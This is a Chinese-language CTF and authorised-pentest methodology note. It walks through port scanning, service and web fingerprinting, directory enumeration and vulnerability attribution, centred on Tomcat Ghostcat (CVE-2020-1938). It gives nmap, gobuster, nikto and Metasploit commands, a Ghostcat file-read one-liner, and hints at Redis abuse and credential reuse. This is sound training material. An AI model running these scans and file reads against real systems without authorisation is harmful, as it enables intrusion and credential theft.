---
aliases:
  - "/knowledge/ctfshow/ctf_%E9%9D%B6%E5%9C%BA%E9%80%9A%E7%94%A8%E8%A7%A3%E9%A2%98%E6%B5%81%E7%A8%8B/"
---
# CTF 靶场通用解题流程

## 1. 判断

这份文档适用于以下场景：

- CTF Web / 服务型靶场
- 授权渗透测试中的初始信息收集与漏洞验证
- 未知漏洞信息下，通过端口、服务、组件、行为特征逐步定位漏洞

本文的目标不是“背 CVE 编号”，而是建立一套稳定可复用的流程：

1. 先发现资产
2. 再识别服务
3. 再收集组件特征
4. 再归因到漏洞族
5. 最后做无害验证

像 `CVE-2020-1938` 这种题，正确思路不是一开始知道它叫 Ghostcat，而是从：

- `8009/tcp` 开放
- 服务识别为 `AJP13`
- 同机存在 `Tomcat`
- AJP 可未授权访问

逐步收敛到 `Tomcat Ghostcat`。

---

## 2. 关键线索

做这类题时，优先关注以下线索。

### 2.1 端口线索

常见 Web 及中间件端口：

- `80` / `443`：HTTP / HTTPS
- `8080` / `8443`：常见 Java Web / Tomcat / 管理面
- `8009`：AJP
- `7001`：WebLogic
- `1099`：RMI
- `2375`：Docker API
- `3306`：MySQL
- `5432`：PostgreSQL
- `6379`：Redis
- `27017`：MongoDB
- `11211`：Memcached

### 2.2 组件线索

通过标题、响应头、报错页、图标、默认页面，判断组件类型：

- `Apache Tomcat`
- `Jenkins`
- `Struts`
- `Spring Boot`
- `WebLogic`
- `JBoss`
- `Nginx`
- `Apache httpd`
- `PHPMyAdmin`
- `WordPress`
- `Drupal`

### 2.3 行为线索

比版本号更重要的是“行为”：

- 是否有默认页面
- 是否暴露管理端点
- 是否存在调试接口
- 是否能读配置文件
- 是否可列目录
- 是否有上传点
- 是否有未授权接口
- 是否存在异常报错回显

### 2.4 漏洞归因线索

不要只记单个 CVE，而是先记住“服务特征 -> 漏洞族”：

- `Tomcat + AJP 8009` -> 优先怀疑 `Ghostcat`
- `WebLogic + 7001` -> 优先看历史 RCE / 反序列化
- `Jenkins` -> 优先看匿名访问、脚本控制台、历史未授权
- `Struts` -> 优先看 OGNL 类漏洞
- `Spring Boot Actuator` -> 优先看敏感端点暴露
- `Redis 未授权` -> 优先看写公钥 / 写计划任务 / 主从利用

---

## 3. 解题步骤

下面是一套建议固定使用的实战流程。

## 3.1 第一步：确认目标与网络可达性

先确认目标是否存活，不要直接上重扫描。

```bash
ping -c 1 <TARGET_IP>
```

如果目标禁 ICMP，也可以直接进入端口扫描。

```bash
nmap -Pn <TARGET_IP>
```

说明：

- `-Pn` 表示跳过主机发现，适合靶场里 ICMP 被禁的情况

---

## 3.2 第二步：全端口发现

目标是找出真正暴露的服务面。

```bash
nmap -Pn -sS -p- --min-rate 3000 -oA fullscan <TARGET_IP>
```

参数说明：

- `-sS`：SYN 扫描
- `-p-`：扫描全部 TCP 端口
- `--min-rate 3000`：提高速度，靶场里常用
- `-oA`：同时输出普通、grepable、xml 结果

关注输出中的：

- 开放端口
- 是否是高价值端口
- 端口组合是否有明显组件特征

例如：

```text
80/tcp   open  http
8080/tcp open  http-proxy
8009/tcp open  ajp13
```

这时就应联想到：

- 有 Java Web 的可能
- 有 Tomcat / AJP 相关攻击面

---

## 3.3 第三步：服务识别与基础脚本探测

对开放端口做版本识别。

```bash
nmap -Pn -sV -sC -p <PORTS> -oA svcscan <TARGET_IP>
```

例如：

```bash
nmap -Pn -sV -sC -p 80,443,8080,8009 -oA svcscan <TARGET_IP>
```

这一阶段要回答：

- 这是什么服务
- 是什么产品
- 是否可能拿到版本
- 有没有默认脚本可直接给出额外信息

重点观察：

- `Server` 头
- Title
- 证书主题
- Nmap 对服务的识别结果

示例：

```text
8009/tcp open  ajp13
8080/tcp open  http    Apache Tomcat/Coyote JSP engine
```

这时就已经能初步构建攻击面模型：

- `8080`：Tomcat Web
- `8009`：AJP 暴露

---

## 3.4 第四步：Web 指纹识别

只要有 HTTP/HTTPS，就做 Web 指纹和手工观察。

```bash
whatweb http://<TARGET_IP>:8080
curl -i http://<TARGET_IP>:8080
curl -skI https://<TARGET_IP>:8443
nikto -h http://<TARGET_IP>:8080
```

你要观察：

- 网站标题
- 是否存在默认页面
- `Server` 头
- `Set-Cookie`
- 报错页中的路径、版本、框架名
- 是否暴露 `/manager/html`、`/host-manager/html`、`/docs/`

常见 Tomcat 线索：

- `Apache Tomcat`
- `Apache-Coyote/1.1`
- 默认欢迎页
- `JSP` 报错页

---

## 3.5 第五步：目录与路径枚举

如果 Web 有响应，继续目录枚举。

```bash
gobuster dir -u http://<TARGET_IP>:8080 -w /usr/share/wordlists/dirb/common.txt
```

或者：

```bash
ffuf -u http://<TARGET_IP>:8080/FUZZ -w /usr/share/wordlists/dirb/common.txt
```

关注：

- `/admin`
- `/login`
- `/manager`
- `/host-manager`
- `/api`
- `/actuator`
- `/upload`
- `/backup`
- `/test`

目的不是盲扫，而是辅助确认组件和功能点。

---

## 3.6 第六步：特殊服务专项枚举

一旦发现高价值中间件端口，立即专项枚举。

### AJP 端口 8009

```bash
nmap -Pn -p 8009 --script ajp-headers,ajp-methods <TARGET_IP>
```

如果要直接通过 AJP 请求路径：

```bash
nmap -Pn -p 8009 --script ajp-request --script-args 'ajp-request.path=/'
```

意义：

- 确认确实是 AJP
- 验证是否对外可访问
- 为后续漏洞验证做准备

### RMI 1099

```bash
nmap -Pn -sV -p 1099 <TARGET_IP>
```

如果确认是 Java RMI，再考虑专项工具。

### WebLogic 7001

```bash
nmap -Pn -sV -p 7001,7002 <TARGET_IP>
curl -i http://<TARGET_IP>:7001/
```

### Redis 6379

```bash
nmap -Pn -sV -p 6379 <TARGET_IP>
redis-cli -h <TARGET_IP> ping
```

---

## 3.7 第七步：漏洞归因

这一步是关键：从“服务事实”归因到“漏洞方向”。

错误方式：

- 看到 Tomcat 就盲打所有 Tomcat 漏洞

正确方式：

- 先根据暴露面判断可能的攻击族
- 再选择验证最小、成功率最高的点

例如：

### 例 1：Tomcat + 8009

归因思路：

- 开放 `8009`
- 服务为 `AJP13`
- 另有 `8080` / `Tomcat`
- AJP 面向外部

优先怀疑：

- `CVE-2020-1938` / Ghostcat

### 例 2：Jenkins

归因思路：

- 页面标题或路径显示 Jenkins
- 先看匿名访问能力
- 再看版本和脚本控制台

### 例 3：Spring Boot

归因思路：

- 看响应头、错误页、Actuator
- 优先探测 `/actuator`、`/env`、`/heapdump`、`/mappings`

---

## 3.8 第八步：无害验证

先验证，再考虑是否利用。

对于 `Ghostcat`，建议直接使用 Metasploit 辅助模块进行验证：

```bash
msfconsole -q -x "use auxiliary/admin/http/tomcat_ghostcat; set RHOSTS <TARGET_IP>; set RPORT 8009; check; run; exit"
```

这个模块的默认读取文件是：

```text
/WEB-INF/web.xml
```

如果能够成功读取，说明：

- AJP 暴露且可访问
- 目标命中 Ghostcat 风险

这类验证符合“只做漏洞验证，不执行破坏性操作”的要求。

---

## 3.9 第九步：基于验证结果决定下一步

验证成功后，不要立即乱打 payload，要结合题目目标做决策。

可能的下一步包括：

- 继续读取更多配置文件
- 查数据库配置
- 查源码路径
- 查管理员凭据
- 查上传点
- 查是否能结合文件上传走到 RCE

验证失败则说明：

- 组件可能已修复
- AJP 访问可能有限制
- 并非该漏洞

此时应回到“服务面”继续分析，而不是卡死在一个 CVE 上。

---

## 4. Payload / 脚本

## 4.1 通用初扫脚本

```bash
#!/bin/bash
set -e

TARGET="$1"

if [ -z "$TARGET" ]; then
  echo "Usage: $0 <target-ip>"
  exit 1
fi

echo "[*] Full TCP scan"
nmap -Pn -sS -p- --min-rate 3000 -oA "${TARGET}_fullscan" "$TARGET"

echo "[*] Common service detection"
nmap -Pn -sV -sC \
  -p 21,22,23,25,53,80,110,111,135,139,143,443,445,873,993,995,1433,1521,2049,2181,2375,3306,3389,5432,5900,6379,7001,8009,8080,8081,8443,9000,9200,11211,27017 \
  -oA "${TARGET}_svcscan" "$TARGET"

echo "[*] HTTP quick check"
for port in 80 443 8080 8081 8443; do
  curl -skI "http://$TARGET:$port" || true
  curl -skI "https://$TARGET:$port" || true
done

echo "[*] AJP quick check"
nmap -Pn -p 8009 --script ajp-headers,ajp-methods -oA "${TARGET}_ajp" "$TARGET" || true
```

## 4.2 Tomcat / Ghostcat 专项验证脚本

```bash
#!/bin/bash
set -e

TARGET="$1"

if [ -z "$TARGET" ]; then
  echo "Usage: $0 <target-ip>"
  exit 1
fi

echo "[*] Scan Tomcat related ports"
nmap -Pn -sV -sC -p 8080,8009 "$TARGET"

echo "[*] Enumerate AJP"
nmap -Pn -p 8009 --script ajp-headers,ajp-methods "$TARGET"

echo "[*] Verify Ghostcat"
msfconsole -q -x "use auxiliary/admin/http/tomcat_ghostcat; set RHOSTS $TARGET; set RPORT 8009; check; run; exit"
```

## 4.3 手工快速命令模板

### 全端口

```bash
nmap -Pn -sS -p- --min-rate 3000 <TARGET_IP>
```

### 服务识别

```bash
nmap -Pn -sV -sC -p <PORTS> <TARGET_IP>
```

### Web 指纹

```bash
whatweb http://<TARGET_IP>:<PORT>
curl -i http://<TARGET_IP>:<PORT>
nikto -h http://<TARGET_IP>:<PORT>
```

### 目录扫描

```bash
gobuster dir -u http://<TARGET_IP>:<PORT> -w /usr/share/wordlists/dirb/common.txt
```

### AJP 枚举

```bash
nmap -Pn -p 8009 --script ajp-headers,ajp-methods <TARGET_IP>
```

### Ghostcat 验证

```bash
msfconsole -q -x "use auxiliary/admin/http/tomcat_ghostcat; set RHOSTS <TARGET_IP>; set RPORT 8009; run; exit"
```

---

## 5. 使用方法

## 5.1 优先使用你的 Kali 虚拟机

已知你的 Kali SSH 别名为：

```bash
ssh kali-mem
```

你本地共享目录为：

```text
S:\share
```

Kali 中对应路径为：

```text
~/Desktop/share
```

因此你可以在 Windows 下把脚本存到：

```text
S:\share\misc\
```

然后在 Kali 中执行：

```bash
chmod +x ~/Desktop/share/misc/<script>.sh
~/Desktop/share/misc/<script>.sh <TARGET_IP>
```

## 5.2 建议固定执行顺序

```bash
nmap -Pn -sS -p- --min-rate 3000 <TARGET_IP>
nmap -Pn -sV -sC -p <开放端口列表> <TARGET_IP>
whatweb http://<TARGET_IP>:<WEB端口>
curl -i http://<TARGET_IP>:<WEB端口>
nikto -h http://<TARGET_IP>:<WEB端口>
gobuster dir -u http://<TARGET_IP>:<WEB端口> -w /usr/share/wordlists/dirb/common.txt
```

如果发现 `8009`：

```bash
nmap -Pn -p 8009 --script ajp-headers,ajp-methods <TARGET_IP>
msfconsole -q -x "use auxiliary/admin/http/tomcat_ghostcat; set RHOSTS <TARGET_IP>; set RPORT 8009; check; run; exit"
```

---

## 6. 结果判断

## 6.1 如何判断自己是否走在正确路径上

你应该能不断回答这些问题：

1. 目标暴露了哪些服务？
2. 哪些服务是高价值服务？
3. 这些服务组合更像什么组件？
4. 这些组件的典型高危点是什么？
5. 我现在做的验证是不是基于事实，而不是盲猜？

## 6.2 Ghostcat 场景判断标准

如果出现以下组合，就应该优先怀疑 `CVE-2020-1938`：

- `8009/tcp open`
- 服务识别为 `ajp13`
- 同机存在 `Tomcat`
- AJP 从你的位置可访问
- `tomcat_ghostcat` 模块能读文件

## 6.3 常见误区

- 只扫 `80/443`，漏掉 `8009`
- 看到 `8080` 只当普通网页，不做中间件联想
- 一上来搜漏洞库，不先做服务归因
- 没确认服务特征就盲打 exploit
- 漏洞验证失败后，不回到基础枚举

---

## 7. 下一步

当你完成基础验证后，下一步通常有三种方向：

### 7.1 继续打该组件

例如：

- 继续读取配置文件
- 继续审计源码
- 提取凭据后尝试后台登录

### 7.2 横向检查相关服务

例如：

- Web 配置里发现数据库凭据
- 数据库端口也开放
- 可以进一步测试数据库访问能力

### 7.3 放弃当前漏洞，回到服务面

如果漏洞验证失败：

- 不要执着一个 CVE
- 回到开放端口、目录、报错页、管理接口
- 重新整理攻击路径

---

## 附：推荐思维模型

以后做类似题，建议固定使用下面这条判断链：

```text
端口 -> 服务 -> 组件 -> 特征 -> 漏洞族 -> 无害验证 -> 深入利用
```

而不是：

```text
网页打开了 -> 搜一下有没有 CVE -> 随便打一把 exploit
```

前者更稳定，也更接近实战。

---

## 附：最小化实战模板

如果你时间紧，只保留下面这套最小流程：

```bash
nmap -Pn -sS -p- --min-rate 3000 <TARGET_IP>
nmap -Pn -sV -sC -p <开放端口> <TARGET_IP>
whatweb http://<TARGET_IP>:<WEB端口>
curl -i http://<TARGET_IP>:<WEB端口>
gobuster dir -u http://<TARGET_IP>:<WEB端口> -w /usr/share/wordlists/dirb/common.txt
```

如果出现 `Tomcat + 8009`：

```bash
nmap -Pn -p 8009 --script ajp-headers,ajp-methods <TARGET_IP>
msfconsole -q -x "use auxiliary/admin/http/tomcat_ghostcat; set RHOSTS <TARGET_IP>; set RPORT 8009; run; exit"
```

这已经足够覆盖你提到的这类题。
